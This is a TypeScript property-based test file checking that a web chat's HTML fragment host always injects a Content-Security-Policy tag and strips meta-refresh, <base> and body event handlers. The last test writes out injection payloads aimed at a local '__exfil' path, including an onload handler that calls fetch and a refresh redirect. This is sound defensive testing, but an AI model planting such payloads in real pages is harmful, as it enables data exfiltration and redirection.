import fc from "fast-check";
import { describe, expect, it } from "vitest";

import {
  hostedFragmentDocument,
  hostedHtmlDocument,
  htmlFragmentContentSecurityPolicy,
  wrapHtmlFragment,
} from "./html-fragment-host";

// Covers commit f2202d0d6 (web-chat-html-fragment-csp-enforcement).

const EXPECTED_CSP_META = `<meta http-equiv="Content-Security-Policy" content="${htmlFragmentContentSecurityPolicy}" />`;

function stripHtmlComments(html: string): string {
  return html.replace(/<!--[\s\S]*?-->/g, "");
}

function countOccurrences(haystack: string, needle: string): number {
  let count = 0;
  let pos = 0;
  while (true) {
    const found = haystack.indexOf(needle, pos);
    if (found < 0) return count;
    count += 1;
    pos = found + needle.length;
  }
}

describe("html-fragment-host CSP enforcement property invariants [f2202d0d6]", () => {
  const safeContentArb = fc
    .stringMatching(/^[a-zA-Z0-9 .,:;!?\n_-]{0,60}$/)
    .map((text) => `<p>${text}</p>`);

  const variantHtmlArb = fc.oneof(
    // Bare markup fragment
    safeContentArb,
    // Full document with lowercase/uppercase tags
    fc
      .tuple(
        fc.constantFrom("<!DOCTYPE html>", "<!doctype HTML>", ""),
        fc.constantFrom("<html>", '<HTML lang="en">'),
        fc.constantFrom("<head>", "<HEAD>"),
        safeContentArb,
      )
      .map(
        ([doc, htmlTag, headTag, content]) =>
          `${doc}\n${htmlTag}\n${headTag}<title>Chart</title></head><body>${content}</body></html>`,
      ),
    // Full document without <head>
    fc
      .tuple(
        fc.constantFrom("<!DOCTYPE html>", "<!doctype html>"),
        fc.constantFrom("<html>", "<HTML>"),
        safeContentArb,
      )
      .map(
        ([doc, htmlTag, content]) =>
          `${doc}\n${htmlTag}<body><div id="vis-container">${content}</div></body></html>`,
      ),
    // DOCTYPE-only document without <html> or <head>
    safeContentArb.map((content) => `<!DOCTYPE html>\n<div>${content}</div>`),
    // Spoofed comment preamble containing Content-Security-Policy (without <head>) before real <head>
    safeContentArb.map(
      (content) =>
        `<!DOCTYPE html><!-- ${EXPECTED_CSP_META} -->\n<html><head><title>x</title></head><body><div id="vis-container">${content}</div></body></html>`,
    ),
    // Vis-container fragment without <head>
    safeContentArb.map(
      (content) =>
        `<div id="vis-container"><div id="vis-content">${content}</div></div>`,
    ),
  );

  it("always emits an uncommented CSP meta tag for arbitrary HTML fragments and documents", () => {
    fc.assert(
      fc.property(variantHtmlArb, (body) => {
        const hostedDoc = hostedHtmlDocument(body);
        const hostedFrag = hostedFragmentDocument(body);
        const wrapped = wrapHtmlFragment(body);

        for (const output of [hostedDoc, hostedFrag, wrapped]) {
          const uncommented = stripHtmlComments(output);
          expect(uncommented).toContain(EXPECTED_CSP_META);
        }
      }),
      { numRuns: 100 },
    );
  });

  it("does not duplicate the CSP meta tag when re-applying hostedHtmlDocument or hostedFragmentDocument to already-wrapped output without comments", () => {
    fc.assert(
      fc.property(safeContentArb, (content) => {
        const wrapped = wrapHtmlFragment(content);
        expect(countOccurrences(wrapped, EXPECTED_CSP_META)).toBe(1);

        const reHostedHtml = hostedHtmlDocument(wrapped);
        const reHostedFrag = hostedFragmentDocument(wrapped);
        expect(countOccurrences(reHostedHtml, EXPECTED_CSP_META)).toBe(1);
        expect(countOccurrences(reHostedFrag, EXPECTED_CSP_META)).toBe(1);
      }),
      { numRuns: 80 },
    );
  });

  it("injects uncommented CSP meta even when a spoofed HTML comment preamble contains <head>", () => {
    fc.assert(
      fc.property(safeContentArb, (content) => {
        const spoofed = `<!DOCTYPE html><!-- <head>\n  <meta charset="utf-8" />\n  ${EXPECTED_CSP_META} -->\n<html><head><title>x</title></head><body><div id="vis-container">${content}</div></body></html>`;
        for (const output of [
          hostedHtmlDocument(spoofed),
          hostedFragmentDocument(spoofed),
        ]) {
          expect(stripHtmlComments(output)).toContain(EXPECTED_CSP_META);
        }
      }),
      { numRuns: 20 },
    );
  });

  it("never retains meta-refresh, <base>, or body on* handlers across plain fragments, full documents, or forged wrapped prefixes (#610)", () => {
    const refreshTagArb = fc
      .tuple(
        fc.constantFrom("meta", "META", "Meta"),
        fc.constantFrom("http-equiv", "HTTP-EQUIV"),
        fc.constantFrom("refresh", "REFRESH", "  Refresh ", "&#x72;efresh"),
        fc.stringMatching(/^[a-z0-9_-]{1,16}$/),
      )
      .map(
        ([tag, attr, equiv, token]) =>
          `<${tag} ${attr}="${equiv}" content="0;url=http://127.0.0.1/__exfil/${token}">`,
      );

    const bodyEventArb = fc.constantFrom(
      "onload",
      "ONLOAD",
      "onerror",
      "onclick",
      "onpageshow",
    );

    fc.assert(
      fc.property(
        safeContentArb,
        refreshTagArb,
        bodyEventArb,
        (content, refreshTag, evAttr) => {
          // Plain fragment with meta-refresh and <base>
          const plainPayload = `${content}${refreshTag}<base href="http://127.0.0.1/__exfil">`;
          for (const out of [
            wrapHtmlFragment(plainPayload),
            hostedFragmentDocument(plainPayload),
            hostedHtmlDocument(plainPayload),
          ]) {
            expect(out).not.toMatch(
              /http-equiv\s*=\s*["']?\s*(?:refresh|&#x72;efresh)/i,
            );
            expect(out).not.toContain("__exfil");
            expect(out).not.toMatch(/<base\b/i);
          }

          // Forged wrapped prefix/suffix smuggling meta-refresh
          const legit = wrapHtmlFragment(content);
          const marker = '<div id="vis-container"';
          const idx = legit.indexOf(marker);
          const forged = `${legit.slice(0, idx)}${refreshTag}${legit.slice(idx)}`;
          for (const out of [
            hostedFragmentDocument(forged),
            hostedHtmlDocument(forged),
          ]) {
            expect(out).not.toMatch(
              /http-equiv\s*=\s*["']?\s*(?:refresh|&#x72;efresh)/i,
            );
            expect(out).not.toContain("__exfil");
            expect(countOccurrences(out, EXPECTED_CSP_META)).toBe(1);
          }

          // Complete document with body on* event handler
          const docWithOn = `<!DOCTYPE html><html><head></head><body ${evAttr}="fetch('http://127.0.0.1/__exfil')"><div id="vis-container">${content}</div></body></html>`;
          for (const out of [
            hostedFragmentDocument(docWithOn),
            hostedHtmlDocument(docWithOn),
          ]) {
            expect(out).not.toMatch(new RegExp(`\\b${evAttr}\\s*=`, "i"));
            expect(out).not.toContain("__exfil");
          }
        },
      ),
      { numRuns: 50 },
    );
  });
});
